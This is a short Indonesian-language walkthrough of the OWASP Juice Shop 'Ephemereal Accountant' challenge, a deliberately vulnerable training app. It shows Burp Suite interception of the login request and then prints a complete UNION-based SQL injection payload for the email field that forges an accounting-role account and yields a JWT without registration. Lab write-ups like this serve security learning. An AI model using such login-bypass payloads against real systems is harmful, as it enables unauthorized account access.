# Ephemereal Accountant

Link: https://juice-shop.herokuapp.com/#/score-board?categories=Injection&showDisabledChallenges=false 

## Step

### 1. Login API Analysis

Mencoba intercept menggunakan Burpsuite di bagian login untuk melihat dan menganalisis request dan cara untuk attack

### 2. Injeksi Payload UNION

Membuat payload yang meniru pembuatannya akun seakan membuat akun asli

```json
{
  "email": "' UNION SELECT * FROM (SELECT 20 AS `id`, 'acc0unt4nt@juice-sh.op' AS `username`, 'acc0unt4nt@juice-sh.op' AS `email`, 'purofuro' AS `password`, 'accounting' AS `role`, '123' AS `deluxeToken`, '1.2.3.4' AS `lastLoginIp`, '/assets/public/images/uploads/default.svg' AS `profileImage`, '' AS `totpSecret`, 1 AS `isActive`, 12983283 AS `createdAt`, 133424 AS `updatedAt`, NULL AS `deletedAt`) AS tmp WHERE '1'='1';--",
  "password": "purofuro"
}
```

### 3. JWT Token Exists

Adanya JWT token dari response menunjukan berhasilnya login ke akun tersebut tanpa adanya sebuah registrasi 

## Bukti Pengerjaan

![image](../assets/EA1.png)
![image](../assets/EA2.png)